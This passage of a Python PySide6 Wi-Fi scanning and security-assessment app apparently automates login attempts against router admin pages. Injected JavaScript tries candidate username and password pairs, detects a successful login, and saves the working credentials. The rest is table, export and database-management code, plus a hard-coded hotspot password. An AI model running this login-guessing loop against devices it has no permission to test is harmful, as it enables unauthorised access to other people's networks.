            "   p.dispatchEvent(new Event('input',{bubbles:true}));"
            "   p.dispatchEvent(new Event('change',{bubbles:true}));"
            "   var f=p.closest('form');"
            "   if(f){var b=f.querySelector('button[type=submit],input[type=submit],button');"
            "    if(b){b.click();resolve(JSON.stringify({ok:1,status:'submitted-click'}));return;}}"
            "   var btns=document.querySelectorAll('button,input[type=button],input[type=submit]');"
            "   for(var i=0;i<btns.length;i++){"
            "    var txt=(btns[i].textContent||btns[i].value||'').toLowerCase();"
            "    if(txt.indexOf('登录')>=0||txt.indexOf('login')>=0||txt.indexOf('sign in')>=0"
            "||txt.indexOf('log in')>=0||txt.indexOf('submit')>=0"
            "||txt.indexOf('确定')>=0||txt.indexOf('确认')>=0){"
            "     btns[i].click();resolve(JSON.stringify({ok:1,status:'submitted-login-btn'}));return;}}"
            "   if(f){f.submit();resolve(JSON.stringify({ok:1,status:'submitted-form'}));return;}"
            "   p.dispatchEvent(new KeyboardEvent('keydown',{key:'Enter',code:'Enter',bubbles:true}));"
            "   p.dispatchEvent(new KeyboardEvent('keyup',{key:'Enter',code:'Enter',bubbles:true}));"
            "   document.dispatchEvent(new KeyboardEvent('keydown',{key:'Enter',code:'Enter',bubbles:true}));"
            "   document.dispatchEvent(new KeyboardEvent('keyup',{key:'Enter',code:'Enter',bubbles:true}));"
            "   resolve(JSON.stringify({ok:1,status:'submitted-enter'}));"
            "  }"
            "  tryOnce();"
            " });"
            "})()")
        self.web.page().runJavaScript(js, 0, self._sec_agent_on_try)
        # 超时保护：10 秒内无任何回调则强制判定失败并刷新，避免浏览器一直卡住
        QTimer.singleShot(10000, self._sec_agent_force_judge)

    def _sec_agent_force_judge(self):
        """兜底超时：JS 无响应时强制判定失败并刷新页面继续。"""
        st = getattr(self, "_sec_agent_state", None)
        if not st or not st.get("checking"):
            return
        st["checking"] = False
        pw = st.get("cur_pw", "")
        user = st.get("cur_user", "")
        self._sec_log_line(
            f"[agent] #{st['idx']} 账号 '{user or '(空)'}'/口令 '{pw or '(空)'}' "
            f"超时无响应，判定失败并刷新页面")
        self._sec_agent_after_fail()

    def _sec_agent_on_try(self, result):
        st = getattr(self, "_sec_agent_state", None)
        if not st:
            return
        pw = st.get("cur_pw", "")
        user = st.get("cur_user", "")
        label = f"{user or '(空)'}/{pw or '(空)'}"
        # 兼容新旧两种返回格式：新格式为 JSON 字符串
        status, info = result, ""
        if isinstance(result, str) and result.strip().startswith("{"):
            try:
                r = json.loads(result)
                status = r.get("status") or ""
                info = r.get("info") or ""
            except ValueError:
                status = result
        self._sec_log_line(
            f"[agent] #{st['idx']} 尝试账号/口令 '{label}' → {status or '?'}")
        if status == "no-password-field":
            # 页面无密码框（可能已登录或非登录页），记录诊断并判定失败刷新
            st["checking"] = False
            if info:
                self._sec_log_line(f"[agent] 页面输入框诊断: {info[:220]}")
            self._sec_log_line("[agent] 页面未找到密码输入框，刷新页面继续")
            self._sec_agent_after_fail()
            return
        # 等待跳转判定
        QTimer.singleShot(1500, self._sec_agent_check)

    def _sec_agent_check(self):
        st = getattr(self, "_sec_agent_state", None)
        if not st or not st.get("checking"):
            return
        # 检查密码框是否消失（含 iframe）、URL 是否跳转，判定是否进入管理界面
        self.web.page().runJavaScript(
            "(function(){"
            " function hasPwd(doc){"
            "  if(!doc)return false;"
            "  if(doc.querySelector('input[type=password]'))return true;"
            "  var frames=doc.querySelectorAll('iframe');"
            "  for(var f=0;f<frames.length;f++){"
            "   try{var fd=frames[f].contentDocument||frames[f].contentWindow.document;"
            "    if(hasPwd(fd))return true;}catch(e){}"
            "  }"
            "  return false;"
            " }"
            " return JSON.stringify({hasPwd:hasPwd(document), url:location.href,"
            " title:document.title||''});"
            "})()", 0, lambda r: self._sec_agent_judge(r))

    def _sec_agent_judge(self, r):
        st = getattr(self, "_sec_agent_state", None)
        if not st or not st.get("checking"):
            return
        st["checking"] = False
        try:
            info = json.loads(r or "{}")
        except ValueError:
            info = {}
        pw = st.get("cur_pw", "")
        user = st.get("cur_user", "")
        url = info.get("url", "")
        has_pwd = info.get("hasPwd", True)
        title = info.get("title", "")
        # 无密码框即认为已离开登录页、进入管理界面 => 登录成功
        success = not has_pwd
        if success:
            self._sec_log_line(
                f"[agent] 账号 '{user or '(空)'}'/口令 '{pw}' 登录成功，"
                f"已进入管理界面 (URL: {url or '?'} 标题: {title or '?'})！"
                f"账号/密码已写入经验库")
            self._sec_store_password(user, pw)
            self._sec_tip_restore()
            return
        self._sec_log_line(
            f"[agent] #{st['idx']} 账号/口令 '{user or '(空)'}/{pw or '(空)'}' "
            f"登录失败，刷新页面继续下一个候选")
        self._sec_agent_after_fail()

    def _sec_agent_after_fail(self):
        """登录失败：刷新浏览器回到登录页，等待 loadFinished 后尝试下一候选。"""
        st = getattr(self, "_sec_agent_state", None)
        if not st:
            return
        if st["idx"] >= len(st["pws"]):
            self._sec_log_line("[agent] 候选账号/口令已全部尝试，未确认成功登录")
            self._sec_tip_restore()
            return
        self.web.reload()

    def _sec_tip_restore(self):
        """登录验证结束，提示切回开发板热点恢复数据同步。"""
        self._sec_log_line(
            "[提示] 验证结束。请将电脑 Wi-Fi 切回开发板热点 "
            "(SSID: FinalDance, 密码: finaldance) 以恢复数据同步。")

    def _sec_store_password(self, user, pw):
        """把验证成功的账号/口令写回经验库，供后续识别与登录复用。"""
        st = getattr(self, "_sec_agent_state", None)
        if not st:
            return
        try:
            conn = sqlite3.connect(self.db_path, timeout=10)
            if user:
                conn.execute(
                    "UPDATE device_knowledge SET default_username=? "
                    "WHERE bssid=?",
                    (user, st["bssid"]))
            conn.execute(
                "UPDATE device_knowledge SET default_password=? "
                "WHERE bssid=?",
                (pw, st["bssid"]))
            conn.commit()
            conn.close()
            self._sec_log_line(
                f"[agent] 已更新经验库 default_username={user or '(空)'} "
                f"default_password={pw}")
        except sqlite3.Error as e:
            self._sec_log_line(f"[agent] 写经验库失败: {e}")

    def _sec_log_line(self, msg):
        if getattr(self, "sec_log", None) is None:
            return
        ts = datetime.now().strftime("%H:%M:%S")
        self.sec_log.append(f"[{ts}] {msg}")

    def refresh_security(self):
        """读取数据库中的网络并执行非侵入式安全评估。"""
        rows = []
        try:
            conn = sqlite3.connect(self.db_path, timeout=10)
            rows = conn.execute(
                "SELECT ssid, bssid, band, channel, security, rssi, is_hidden, "
                "is_present, last_seen FROM networks ORDER BY is_present DESC, rssi DESC"
            ).fetchall()
            conn.close()
        except sqlite3.Error:
            pass

        results = []
        counts = {"critical": 0, "high": 0, "low": 0, "info": 0}
        for ssid, bssid, band, channel, security, rssi, is_hidden, present, last_seen in rows:
            level, grade, notes = assess_network(ssid, security, is_hidden)
            counts[level] += 1
            results.append(
                (ssid, bssid, band, channel, security, rssi, is_hidden,
                 present, last_seen, level, grade, notes))
        self.sec_results = results

        total = len(results)
        self.sec_summary.setText(
            f"共 {total} 个网络（当前可见 {counts['info'] + counts['low'] + counts['high'] + counts['critical']} 个，"
            f"其中在线 {sum(1 for r in results if r[7])} 个）  |  "
            f"<span style='color:{LEVEL_COLORS['critical']}'>严重 {counts['critical']}</span>  "
            f"<span style='color:{LEVEL_COLORS['high']}'>高危 {counts['high']}</span>  "
            f"<span style='color:{LEVEL_COLORS['low']}'>较低 {counts['low']}</span>  "
            f"<span style='color:{LEVEL_COLORS['info']}'>良好 {counts['info']}</span>")
        self.sec_summary.setTextFormat(Qt.RichText)

        self.sec_table.setRowCount(0)
        for r in results:
            ssid, bssid, band, channel, security, rssi, is_hidden, present, last_seen, level, grade, notes = r
            i = self.sec_table.rowCount()
            self.sec_table.insertRow(i)
            cells = [
                str(ssid or ""), str(bssid or ""), str(band or ""),
                str(security or ""), str(rssi or ""),
                f"{LEVEL_CN[level]}({grade})", str(notes or "")]
            for j, v in enumerate(cells):
                item = QTableWidgetItem(v)
                if j == 5:
                    item.setForeground(
                        self._color_for(LEVEL_COLORS[level]))
                    item.setTextAlignment(Qt.AlignCenter)
                if j == 0 and not present:
                    item.setForeground(
                        self._color_for("#8b93a7"))
                self.sec_table.setItem(i, j, item)

        # 底部说明
        off_n = sum(1 for r in results if not r[7])
        self.sec_detail.setText(
            f"注：共 {total} 条记录，其中 {off_n} 个网络当前不在线（历史扫描数据，标记灰色）。"
            f"评估仅基于扫描元数据，口令隐患为默认配置推断，仅供参考。")

    def _color_for(self, css):
        return QColor(css)

    def _on_sec_select(self):
        """点击评估结果行，显示该网络的完整依据。"""
        items = self.sec_table.selectedItems()
        if not items:
            return
        row = items[0].row()
        if 0 <= row < len(self.sec_results):
            r = self.sec_results[row]
            ssid, bssid, band, channel, security, rssi, is_hidden, present, last_seen, level, grade, notes = r
            self.sec_detail.setText(
                f"[{LEVEL_CN[level]}({grade})] {ssid or '(隐藏)'} ({bssid})  "
                f"{band or '?'} 信道{channel or '?'}  加密: {security or '开放'}  "
                f"信号: {rssi or '?'}dBm  "
                f"{'在线' if present else '离线'}  最后可见: {last_seen or '?'}\n评估依据: {notes}")
            self.sec_detail.setStyleSheet(
                f"color: {LEVEL_COLORS[level]}; font-size: 13px;")

    def export_security_report(self):
        """导出安全评估报告（CSV，带 BOM，含当前 DB 全量评估）。"""
        from PySide6.QtWidgets import QFileDialog
        if not getattr(self, "sec_results", None):
            self.refresh_security()
        path, _ = QFileDialog.getSaveFileName(
            self, "导出安全评估报告", "security_report.csv",
            "CSV 文件 (*.csv);;JSON 文件 (*.json)")
        if not path:
            return
        header = ("SSID,BSSID,频段,信道,加密,信号,隐藏,状态,风险等级,安全等级,评估依据")
        lines = [header]
        for r in self.sec_results:
            ssid, bssid, band, channel, security, rssi, is_hidden, present, last_seen, level, grade, notes = r
            state = "在线" if present else "离线"
            def esc(v):
                return '"' + str(v).replace('"', '""') + '"'
            lines.append(",".join(esc(x) for x in (
                ssid, bssid, band, channel, security, rssi,
                1 if is_hidden else 0, state,
                LEVEL_CN[level], grade, notes)))
        with open(path, "w", encoding="utf-8-sig", newline="") as f:
            f.write("\n".join(lines) + "\n")
        self.sec_detail.setText(f"报告已导出到: {path}")
        self.sec_detail.setStyleSheet("color: #34d399; font-size: 13px;")

    # ---- 数据库管理 ----
    def _build_db_page(self):
        page = QWidget()
        lay = QVBoxLayout(page)
        lay.setContentsMargins(16, 14, 16, 14)
        lay.setSpacing(12)

        head = QHBoxLayout()
        title = QLabel("数据库管理")
        title.setStyleSheet("font-size: 22px; font-weight: 700; color: #a5b4fc;")
        sub = QLabel("本地 SQLite 库管理：概览、手动录入网络记录、清理无效记录。")
        sub.setObjectName("muted")
        head.addWidget(title)
        head.addSpacing(12)
        head.addWidget(sub)
        head.addStretch(1)
        btn_refresh = QPushButton("刷新")
        btn_refresh.clicked.connect(self.refresh_db_page)
        head.addWidget(btn_refresh)
        lay.addLayout(head)

        # 数据库概览卡片
        card, cl = self._make_card("数据库概览")
        self.db_info = QLabel("加载中…")
        self.db_info.setObjectName("muted")
        self.db_info.setWordWrap(True)
        cl.addWidget(self.db_info)
        lay.addWidget(card)

        # 手动录入卡片
        mcard, ml = self._make_card("手动录入网络记录")
        r1 = QHBoxLayout()
        r1.addWidget(QLabel("SSID:"))
        self.db_ssid = QLineEdit()
        self.db_ssid.setPlaceholderText("网络名称（可留空=隐藏网络）")
        r1.addWidget(self.db_ssid, 1)
        r1.addWidget(QLabel("BSSID:"))
        self.db_bssid = QLineEdit()
        self.db_bssid.setPlaceholderText("AA:BB:CC:DD:EE:FF")
        self.db_bssid.setMinimumWidth(180)
        r1.addWidget(self.db_bssid, 1)
        ml.addLayout(r1)
        r2 = QHBoxLayout()
        r2.addWidget(QLabel("频段:"))
        self.db_band = QComboBox()
        self.db_band.addItems(["2.4 GHz", "5 GHz", ""])
        r2.addWidget(self.db_band)
        r2.addWidget(QLabel("信道:"))
        self.db_channel = QLineEdit("1")
        self.db_channel.setFixedWidth(50)
        r2.addWidget(self.db_channel)
        r2.addWidget(QLabel("信号(dBm):"))
        self.db_rssi = QLineEdit("-50")
        self.db_rssi.setFixedWidth(55)
        r2.addWidget(self.db_rssi)
        r2.addWidget(QLabel("加密:"))
        self.db_security = QComboBox()
        self.db_security.addItems(["WPA2-PSK", "WPA3-SAE", "WPA-PSK", "WEP", "OPEN", "WPA2/WPA3"])
        r2.addWidget(self.db_security)
        self.db_hidden = QCheckBox("隐藏")
        r2.addWidget(self.db_hidden)
        r2.addStretch(1)
        btn_save = QPushButton("保存录入")
        btn_save.setObjectName("primary")
        btn_save.clicked.connect(self._db_manual_save)
        r2.addWidget(btn_save)
        ml.addLayout(r2)
        self.db_hint = QLabel("")
        self.db_hint.setObjectName("muted")
        ml.addWidget(self.db_hint)
        lay.addWidget(mcard)

        # 网络记录管理
        ncard, nl = self._make_card("网络记录管理（已入库记录）")
        brow = QHBoxLayout()
        self.db_count_lbl = QLabel("")
        self.db_count_lbl.setObjectName("muted")
        brow.addWidget(self.db_count_lbl)
        brow.addStretch(1)
        btn_del = QPushButton("删除选中记录")
        btn_del.setStyleSheet(
            "background:#3a1d1d; color:#f87171; border:1px solid #5b2323;"
            "border-radius:8px; padding:6px 14px;")
        btn_del.clicked.connect(self._db_delete_selected)
        brow.addWidget(btn_del)
        nl.addLayout(brow)
        self.db_table = QTableWidget(0, 8)
        self.db_table.setHorizontalHeaderLabels(
            ["SSID", "BSSID", "频段", "信道", "信号", "加密", "状态", "末次可见"])
        self.db_table.setSelectionBehavior(QAbstractItemView.SelectRows)
        self.db_table.setSelectionMode(QAbstractItemView.ExtendedSelection)
        self.db_table.setEditTriggers(QAbstractItemView.NoEditTriggers)
        self.db_table.verticalHeader().setVisible(False)
        # 所有列等分宽度、统一行高，便于观看
        self.db_table.horizontalHeader().setSectionResizeMode(
            QHeaderView.Stretch)
        self.db_table.verticalHeader().setDefaultSectionSize(28)
        self.db_table.verticalHeader().setMinimumSectionSize(28)
        self.db_table.itemClicked.connect(self._dev_click_keep)
        self.db_table.itemDoubleClicked.connect(self._dev_double_unselect)
        self.db_table.setContextMenuPolicy(Qt.CustomContextMenu)
        self.db_table.customContextMenuRequested.connect(self._db_table_menu)
        nl.addWidget(self.db_table)
        lay.addWidget(ncard, 3)

        # 经验库管理
        kcard, kl = self._make_card("设备识别经验库（device_knowledge）")
        # 手动录入经验
        kr1 = QHBoxLayout()
        kr1.addWidget(QLabel("SSID:"))
        self.kn_ssid = QLineEdit()
        kr1.addWidget(self.kn_ssid, 1)
        kr1.addWidget(QLabel("BSSID:"))
        self.kn_bssid = QLineEdit()
        self.kn_bssid.setPlaceholderText("AA:BB:CC:DD:EE:FF")
        self.kn_bssid.setMinimumWidth(160)
        kr1.addWidget(self.kn_bssid, 1)
        kr1.addWidget(QLabel("厂商:"))
        self.kn_vendor = QLineEdit()
        kr1.addWidget(self.kn_vendor, 1)
        kr1.addWidget(QLabel("型号:"))
        self.kn_model = QLineEdit()
        kr1.addWidget(self.kn_model, 1)
        kl.addLayout(kr1)
        kr2 = QHBoxLayout()
        kr2.addWidget(QLabel("默认账号:"))
        self.kn_user = QLineEdit()
        self.kn_user.setPlaceholderText("多个账号用分号分隔")
        kr2.addWidget(self.kn_user, 1)
        kr2.addWidget(QLabel("默认密码:"))
        self.kn_pwd = QLineEdit()
        self.kn_pwd.setPlaceholderText("多个密码用分号分隔")
        kr2.addWidget(self.kn_pwd, 1)
        kr2.addWidget(QLabel("登录IP:"))
        self.kn_login_ip = QLineEdit()
        self.kn_login_ip.setPlaceholderText("如 1.1.1.5")
        kr2.addWidget(self.kn_login_ip, 1)
        kr2.addWidget(QLabel("置信度:"))
        self.kn_conf = QComboBox()
        self.kn_conf.addItems(["高", "中", "低"])
        kr2.addWidget(self.kn_conf)
        btn_ksave = QPushButton("保存经验")
        btn_ksave.setObjectName("primary")
        btn_ksave.clicked.connect(self._db_know_save)
        kr2.addWidget(btn_ksave)
        btn_kclear = QPushButton("清空表单")
        btn_kclear.clicked.connect(self._db_know_form_clear)
        kr2.addWidget(btn_kclear)
        kr2.addStretch(1)
        kl.addLayout(kr2)
        krow = QHBoxLayout()
        self.db_kcount_lbl = QLabel("")
        self.db_kcount_lbl.setObjectName("muted")
        krow.addWidget(self.db_kcount_lbl)
        krow.addStretch(1)
        btn_kdel = QPushButton("删除选中经验")
        btn_kdel.setStyleSheet(
            "background:#3a1d1d; color:#f87171; border:1px solid #5b2323;"
            "border-radius:8px; padding:6px 14px;")
        btn_kdel.clicked.connect(self._db_delete_knowledge)
        krow.addWidget(btn_kdel)
        kl.addLayout(krow)
        self.db_know_table = QTableWidget(0, 8)
        self.db_know_table.setHorizontalHeaderLabels(
            ["SSID", "BSSID", "厂商", "型号", "默认账号", "默认密码", "登录IP", "置信度"])
        self.db_know_table.setSelectionBehavior(QAbstractItemView.SelectRows)
        self.db_know_table.setSelectionMode(QAbstractItemView.ExtendedSelection)
        self.db_know_table.setEditTriggers(QAbstractItemView.NoEditTriggers)
        self.db_know_table.verticalHeader().setVisible(False)
        # 所有列等分宽度、统一行高，便于观看
        self.db_know_table.horizontalHeader().setSectionResizeMode(
            QHeaderView.Stretch)
        self.db_know_table.verticalHeader().setDefaultSectionSize(28)
        self.db_know_table.verticalHeader().setMinimumSectionSize(28)
        self.db_know_table.itemClicked.connect(self._dev_click_keep)
        self.db_know_table.itemDoubleClicked.connect(self._dev_double_unselect)
        self.db_know_table.setContextMenuPolicy(Qt.CustomContextMenu)
        self.db_know_table.customContextMenuRequested.connect(
            self._db_know_menu)
        kl.addWidget(self.db_know_table)
        lay.addWidget(kcard, 2)

        return page

    def refresh_db_page(self):
        """刷新数据库概览与记录表。"""
        conn = wdb.connect_db(self.db_path)  # 确保 networks/scan_history 表存在
        try:
            self._knowledge_ensure_cols(conn)
            n_net = conn.execute("SELECT COUNT(*) FROM networks").fetchone()[0]
            n_hist = conn.execute("SELECT COUNT(*) FROM scan_history").fetchone()[0]
            try:
                n_know = conn.execute("SELECT COUNT(*) FROM device_knowledge").fetchone()[0]
            except sqlite3.Error:
                n_know = 0
            rows = conn.execute(
                "SELECT ssid, bssid, band, channel, rssi, security, is_present, "
                "COALESCE(last_seen,'') FROM networks ORDER BY is_present DESC, "
                "rssi DESC").fetchall()
            krows = conn.execute(
                "SELECT ssid, bssid, vendor, model, default_username, "
                "default_password, login_ip, confidence "
                "FROM device_knowledge ORDER BY created_at DESC").fetchall()
        except sqlite3.Error as e:
            conn.close()
            self.db_info.setText(f"数据库打开失败: {e}")
            return
        conn.close()

        size = os.path.getsize(self.db_path)
        size_txt = f"{size/1024:.0f} KB" if size < 1024 * 1024 else f"{size/1024/1024:.1f} MB"
        self.db_info.setText(
            f"路径: {os.path.abspath(self.db_path)}\n"
            f"文件大小: <span style='color:#34d399'>{size_txt}</span>    "
            f"网络记录: <span style='color:#34d399'>{n_net}</span>    "
            f"快照轮数: <span style='color:#34d399'>{n_hist}</span>    "
            f"识别经验: <span style='color:#34d399'>{n_know}</span>")
        self.db_info.setTextFormat(Qt.RichText)

        self.db_table.setRowCount(0)
        for r in rows:
            i = self.db_table.rowCount()
            self.db_table.insertRow(i)
            vals = [str(r[0] or ""), str(r[1] or ""), str(r[2] or ""),
                    str(r[3] or ""), str(r[4] or ""), str(r[5] or ""),
                    "在线" if r[6] else "离线", str(r[7] or "")]
            for j, v in enumerate(vals):
                it = QTableWidgetItem(v)
                if j == 6:
                    it.setForeground(self._color_for(
                        "#34d399" if r[6] else "#8b93a7"))
                if j == 0 and not r[6]:
                    it.setForeground(self._color_for("#8b93a7"))
                self.db_table.setItem(i, j, it)
        self.db_count_lbl.setText(f"共 {len(rows)} 条记录")

        self.db_know_table.setRowCount(0)
        for r in krows:
            i = self.db_know_table.rowCount()
            self.db_know_table.insertRow(i)
            for j, v in enumerate(r[:8]):
                self.db_know_table.setItem(i, j, QTableWidgetItem(str(v or "")))
        self.db_kcount_lbl.setText(f"共 {len(krows)} 条经验")

    def _db_manual_save(self):
        """手动录入/更新一条网络记录（以 BSSID 为主键）。"""
        ssid = self.db_ssid.text().strip()
        bssid = self.db_bssid.text().strip().lower()
        if not bssid:
            self._db_set_hint("BSSID 不能为空", error=True)
            return
        if not re.fullmatch(r"([0-9a-f]{2}:){5}[0-9a-f]{2}", bssid):
            self._db_set_hint("BSSID 格式应为 AA:BB:CC:DD:EE:FF", error=True)
            return
        band = self.db_band.currentText()
        ch_txt = self.db_channel.text().strip() or "0"
        rssi_txt = self.db_rssi.text().strip() or "0"
        try:
            channel = int(ch_txt)
            rssi = int(rssi_txt)
        except ValueError:
            self._db_set_hint("信道/信号必须为数字", error=True)
            return
        security = self.db_security.currentText()
        is_hidden = 1 if self.db_hidden.isChecked() else 0
        now = wdb.now_str()
        try:
            conn = sqlite3.connect(self.db_path, timeout=10)
            old = conn.execute(
                "SELECT bssid FROM networks WHERE bssid=?", (bssid,)).fetchone()
            if old:
                conn.execute(
                    "UPDATE networks SET ssid=?, rssi=?, channel=?, band=?, "
                    "security=?, is_hidden=?, last_seen=?, is_present=1 WHERE bssid=?",
                    (ssid, rssi, channel, band, security, is_hidden, now, bssid))
                op = "更新"
            else:
                conn.execute(
                    "INSERT INTO networks (bssid, ssid, rssi, channel, second_channel, "
                    "band, phy_mode, security, is_hidden, first_seen, last_seen, "
                    "seen_count, is_present) VALUES (?,?,?,?,0,?,?,?,?,?,?,1,1)",
                    (bssid, ssid, rssi, channel, band, "", security, is_hidden,
                     now, now))
                op = "新增"
            conn.commit()
            conn.close()
        except sqlite3.Error as e:
            self._db_set_hint(f"写入失败: {e}", error=True)
            return
        self._db_set_hint(f"{op}成功: {ssid or '(隐藏)'} ({bssid})")
        self.refresh_db_page()
        self.refresh_stats()
        self.refresh_networks()

    def _db_set_hint(self, msg, error=False):
        self.db_hint.setText(msg)
        self.db_hint.setStyleSheet(
            f"color: {'#f87171' if error else '#34d399'};")

    def _db_selected_bssids(self, table):
        """取表格当前选中行的 BSSID 列表（第 1 列）。"""
        rows = sorted({idx.row() for idx in table.selectedIndexes()})
        out = []
        for r in rows:
            it = table.item(r, 1)
            if it and it.text():
                out.append(it.text().strip().lower())
        return out

    def _db_delete_selected(self):
        bssids = self._db_selected_bssids(self.db_table)
        if not bssids:
            self._db_set_hint("请先选中要删除的记录", error=True)
            return
        if QMessageBox.question(
                self, "删除记录",
                f"确定删除 {len(bssids)} 条网络记录吗？\n"
                "仅删除本地数据库记录，不影响开发板扫描。") != QMessageBox.Yes:
            return
        try:
            conn = sqlite3.connect(self.db_path, timeout=10)
            conn.executemany("DELETE FROM networks WHERE bssid=?", [(b,) for b in bssids])
            conn.commit()
            conn.close()
        except sqlite3.Error as e:
            self._db_set_hint(f"删除失败: {e}", error=True)
            return
        self._db_set_hint(f"已删除 {len(bssids)} 条记录")
        self.refresh_db_page()
        self.refresh_stats()
        self.refresh_networks()

    def _db_delete_knowledge(self):
        bssids = self._db_selected_bssids(self.db_know_table)
        if not bssids:
            self._db_set_hint("请先选中要删除的经验记录", error=True)
            return
        if QMessageBox.question(
                self, "删除经验",
                f"确定删除 {len(bssids)} 条识别经验吗？\n"
                "删除后将无法复用已保存的识别结果。") != QMessageBox.Yes:
            return
        try:
            conn = sqlite3.connect(self.db_path, timeout=10)
            self._knowledge_ensure_cols(conn)
            conn.executemany(
                "DELETE FROM device_knowledge WHERE bssid=?", [(b,) for b in bssids])
            conn.commit()
            conn.close()
        except sqlite3.Error as e:
            self._db_set_hint(f"删除失败: {e}", error=True)
            return
        self._db_set_hint(f"已删除 {len(bssids)} 条经验")
        self.refresh_db_page()

    # ---- 数据库管理：右键菜单 ----
    def _db_table_menu(self, pos):
        """网络记录表右键菜单：编辑/新增/删除。"""
        menu = QMenu(self)
        row = self.db_table.rowAt(pos.y())
        has_row = row >= 0
        if has_row:
            menu.addAction("编辑此记录（载入到录入表单）",
                           lambda: self._db_edit_row(row))
            menu.addAction("删除此记录",
                           lambda: self._db_delete_row(row))
            menu.addSeparator()
        menu.addAction("新增记录（清空表单）", self._db_form_clear)
        menu.addAction("刷新列表", self.refresh_db_page)
        menu.exec(self.db_table.viewport().mapToGlobal(pos))

    def _db_know_menu(self, pos):
        """经验库表右键菜单：编辑/新增/删除。"""
        menu = QMenu(self)
        row = self.db_know_table.rowAt(pos.y())
        if row >= 0:
            menu.addAction("编辑此经验（载入到录入表单）",
                           lambda: self._db_know_edit_row(row))
            menu.addAction("删除此经验",
                           lambda: self._db_delete_knowledge_row(row))
            menu.addSeparator()
        menu.addAction("新增经验（清空表单）", self._db_know_form_clear)
        menu.addAction("刷新列表", self.refresh_db_page)
        menu.exec(self.db_know_table.viewport().mapToGlobal(pos))

    def _db_edit_row(self, row):
        """把选中行的内容载入手动录入表单，便于修改后保存。"""
        def cell(c):
            it = self.db_table.item(row, c)
            return it.text() if it else ""
        self.db_ssid.setText(cell(0))
        self.db_bssid.setText(cell(1))
        band = cell(2)
        idx = self.db_band.findText(band)
        self.db_band.setCurrentIndex(idx if idx >= 0 else 0)
        self.db_channel.setText(cell(3))
        self.db_rssi.setText(cell(4))
        sec = cell(5)
        idx = self.db_security.findText(sec)
        self.db_security.setCurrentIndex(idx if idx >= 0 else 0)
        self.db_hidden.setChecked(False)
        self.db_table.selectRow(row)
        self._db_set_hint(f"已载入记录 {cell(1)}，可修改后保存")

    def _db_delete_row(self, row):
        bssid = self.db_table.item(row, 1).text().strip().lower()
        if QMessageBox.question(
                self, "删除记录",
                f"确定删除该记录（{bssid}）吗？") != QMessageBox.Yes:
            return
        try:
            conn = sqlite3.connect(self.db_path, timeout=10)
            conn.execute("DELETE FROM networks WHERE bssid=?", (bssid,))
            conn.commit()
            conn.close()
        except sqlite3.Error as e:
            self._db_set_hint(f"删除失败: {e}", error=True)
            return
        self._db_set_hint(f"已删除 {bssid}")
        self.refresh_db_page()
        self.refresh_stats()
        self.refresh_networks()

    def _db_delete_knowledge_row(self, row):
        bssid = self.db_know_table.item(row, 1).text().strip().lower()
        if QMessageBox.question(
                self, "删除经验", f"确定删除该条经验（{bssid}）吗？") != QMessageBox.Yes:
            return
        try:
            conn = sqlite3.connect(self.db_path, timeout=10)
            self._knowledge_ensure_cols(conn)
            conn.execute("DELETE FROM device_knowledge WHERE bssid=?", (bssid,))
            conn.commit()
            conn.close()
        except sqlite3.Error as e:
            self._db_set_hint(f"删除失败: {e}", error=True)
            return
        self._db_set_hint(f"已删除经验 {bssid}")
        self.refresh_db_page()

    def _db_form_clear(self):
        """清空手动录入表单，准备新增记录。"""
        self.db_ssid.clear()
        self.db_bssid.clear()
        self.db_channel.setText("1")
        self.db_rssi.setText("-50")
        self.db_hidden.setChecked(False)
        self.db_bssid.setFocus()
        self._db_set_hint("请填写新记录，然后点击保存录入")

    # ---- 经验库：手动录入 / 右键编辑 ----
    def _db_know_save(self):
        """保存一条经验（以 BSSID 为主键，存在则更新）。"""
        ssid = self.kn_ssid.text().strip()
        bssid = self.kn_bssid.text().strip().lower()
        if not bssid:
            self._db_set_hint("经验 BSSID 不能为空", error=True)
            return
        if not re.fullmatch(r"([0-9a-f]{2}:){5}[0-9a-f]{2}", bssid):
            self._db_set_hint("经验 BSSID 格式应为 AA:BB:CC:DD:EE:FF", error=True)
            return
        vendor = self.kn_vendor.text().strip()
        model = self.kn_model.text().strip()
        user = self.kn_user.text().strip()
        pwd = self.kn_pwd.text().strip()
        login_ip = self.kn_login_ip.text().strip()
        conf = self.kn_conf.currentText()
        now = wdb.now_str()
        try:
            conn = sqlite3.connect(self.db_path, timeout=10)
            self._knowledge_ensure_cols(conn)
            old = conn.execute(
                "SELECT bssid FROM device_knowledge WHERE bssid=?", (bssid,)).fetchone()
            if old:
                conn.execute(
                    "UPDATE device_knowledge SET ssid=?, vendor=?, model=?, "
                    "default_username=?, default_password=?, login_ip=?, "
                    "confidence=?, raw=?, created_at=? WHERE bssid=?",
                    (ssid, vendor, model, user, pwd, login_ip, conf,
                     f"manual:{now}", now, bssid))
                op = "更新"
            else:
                conn.execute(
                    "INSERT INTO device_knowledge (bssid, ssid, vendor, model, "
                    "device_type, default_username, default_password, login_ip, "
                    "confidence, basis, raw, created_at) VALUES (?,?,?,?,?,?,?,?,?,?,?,?)",
                    (bssid, ssid, vendor, model, "", user, pwd, login_ip, conf,
                     "手动录入", f"manual:{now}", now))
                op = "新增"
            conn.commit()
            conn.close()
        except sqlite3.Error as e:
            self._db_set_hint(f"经验保存失败: {e}", error=True)
            return
        self._db_set_hint(f"经验{op}成功: {ssid or '(隐藏)'} ({bssid})")
        self.refresh_db_page()

    def _db_know_edit_row(self, row):
        """把选中行载入经验录入表单，便于修改后保存。"""
        def cell(c):
            it = self.db_know_table.item(row, c)
            return it.text() if it else ""
        self.kn_ssid.setText(cell(0))
        self.kn_bssid.setText(cell(1))
        self.kn_vendor.setText(cell(2))
        self.kn_model.setText(cell(3))
        self.kn_user.setText(cell(4))
        self.kn_pwd.setText(cell(5))
        self.kn_login_ip.setText(cell(6))
        conf = cell(7)
        idx = self.kn_conf.findText(conf)
        self.kn_conf.setCurrentIndex(idx if idx >= 0 else 0)
        self.db_know_table.selectRow(row)
        self._db_set_hint(f"已载入经验 {cell(1)}，可修改后保存")

    def _db_know_form_clear(self):
        """清空经验录入表单，准备新增。"""
        self.kn_ssid.clear()
        self.kn_bssid.clear()
        self.kn_vendor.clear()
        self.kn_model.clear()
        self.kn_user.clear()
        self.kn_pwd.clear()
        self.kn_login_ip.clear()
        self.kn_conf.setCurrentIndex(0)
        self.kn_bssid.setFocus()
        self._db_set_hint("请填写新经验，然后点击保存经验")

    def _build_settings_page(self):
        page = QWidget()
        lay = QVBoxLayout(page)
        lay.setContentsMargins(16, 14, 16, 14)
        lay.setSpacing(12)

        title = QLabel("设置")
        title.setStyleSheet("font-size: 22px; font-weight: 700; color: #a5b4fc;")
        lay.addWidget(title)

